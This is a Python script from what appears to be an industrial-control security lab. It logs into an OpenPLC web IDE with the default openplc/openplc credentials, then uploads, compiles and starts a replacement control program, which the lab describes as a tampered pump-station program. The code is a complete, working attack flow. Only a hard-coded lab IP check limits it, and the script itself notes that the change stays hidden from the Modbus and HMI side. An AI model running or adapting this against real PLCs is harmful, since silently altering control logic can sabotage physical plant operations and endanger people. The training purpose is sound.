#!/usr/bin/env python3
"""
OT 6 / OT 7 - Upload a new program to PLC 1 through the OpenPLC web IDE.

The highest-impact OT attack: change the control LOGIC itself, not just send
Modbus commands. OpenPLC's web IDE (port 8080) still has its factory login
openplc/openplc (see plc_connection.ini on the EWS), so anyone who can reach
port 8080 can replace the program. This script does exactly what the web UI
does, step by step:

  1. POST /login                    (default credentials)
  2. POST /upload-program           (multipart file upload; server renames it)
  3. POST /upload-program-action    (register it: name, description)
  4. GET  /compile-program?file=... (compile; poll /compilation-logs)
  5. GET  /start_plc                (run it)

LAB ONLY: runs against the Aquavia lab PLC at 10.10.1.10 and nothing else.

Run (normally through the lab wrapper, which copies the .st in for you):
  ./lab replay upload                       # uploads the OT 4 tampered program
  ./lab replay upload my_program.st         # any ST file
In the attacker:
  python3 09_program_upload.py --file /tmp/upload.st --name "pump v5"
"""
import os, re, sys, time, argparse
import requests

PLC_IP = os.getenv("PLC_IP", "10.10.1.10")
LAB_PLCS = {"10.10.1.10"}                    # refuse anything outside the lab


def step(n, msg):
    print(f"  [{n}/5] {msg}", flush=True)


def wait_idle(s, base, label, timeout=90):
    """OpenPLC answers every page with 'Compiling...' while a build runs."""
    end = time.time() + timeout
    while time.time() < end:
        try:
            if "Compiling" not in s.get(f"{base}/dashboard", timeout=5).text:
                return True
        except requests.RequestException:
            pass
        time.sleep(2)
    print(f"        {label}: still compiling after {timeout}s")
    return False


def main():
    ap = argparse.ArgumentParser(description="upload + run an ST program on the lab PLC via the OpenPLC web IDE")
    ap.add_argument("--file", default="/tmp/upload.st", help="ST file to upload")
    ap.add_argument("--name", default="Pump Station hotfix", help="program name shown in the dashboard")
    ap.add_argument("--descr", default="uploaded via web IDE", help="program description")
    ap.add_argument("--plc", default=PLC_IP)
    ap.add_argument("--user", default="openplc")
    ap.add_argument("--password", default="openplc")
    a = ap.parse_args()

    if a.plc not in LAB_PLCS:
        sys.exit(f"[!] {a.plc} is not the lab PLC - refusing (lab only).")
    if not os.path.isfile(a.file):
        sys.exit(f"[!] no such file: {a.file}")
    base = f"http://{a.plc}:8080"
    s = requests.Session()

    print(f"\n  Program upload to {base}  (file: {os.path.basename(a.file)})\n")
    step(1, f"login as {a.user}/{a.password} ...")
    try:
        r = s.post(f"{base}/login", data={"username": a.user, "password": a.password}, timeout=10)
    except requests.RequestException as e:
        sys.exit(f"[!] cannot reach {base}: {e}")
    if "login" in r.url and "Dashboard" not in r.text:
        sys.exit("[!] login failed (credentials changed? good!)")
    print("        logged in")

    wait_idle(s, base, "before upload")
    step(2, "upload the file ...")
    with open(a.file, "rb") as f:
        r = s.post(f"{base}/upload-program", files={"file": ("program.st", f, "text/plain")}, timeout=20)
    m = re.search(r"value='(\d+\.st)' id='prog_file'", r.text)
    if not m:
        sys.exit("[!] upload rejected (no server file name in the answer)")
    server_file = m.group(1)
    print(f"        stored on the PLC as {server_file}")

    step(3, "register it ...")
    r = s.post(f"{base}/upload-program-action", data={
        "prog_name": a.name, "prog_descr": a.descr,
        "prog_file": server_file, "epoch_time": str(int(time.time()))}, timeout=20)
    print(f"        HTTP {r.status_code}")

    step(4, "compile ...")
    s.get(f"{base}/compile-program", params={"file": server_file}, timeout=20)
    # /compilation-logs returns the build log so far; poll until it is done
    logs = ""
    for _ in range(90):
        time.sleep(2)
        try:
            logs = s.get(f"{base}/compilation-logs", timeout=30).text
        except requests.RequestException:
            continue
        if "Compilation finished" in logs:
            break
    if "finished successfully" not in logs:
        print("\n".join(logs.splitlines()[-8:]))
        sys.exit("[!] compile failed - the PLC keeps its old program")
    print("        compiled OK")

    step(5, "start the PLC ...")
    s.get(f"{base}/start_plc", timeout=20)
    time.sleep(2)
    dash = s.get(f"{base}/dashboard", timeout=10).text
    run = "Running" if "Running</font>" in dash else "NOT running"
    print(f"        PLC status: {run}, program: {a.name} ({server_file})\n")
    print("  The PLC now runs your logic. Nothing on the Modbus side changed:")
    print("  same registers, same HMI. Only the program (and its hash) did.\n")


if __name__ == "__main__":
    main()
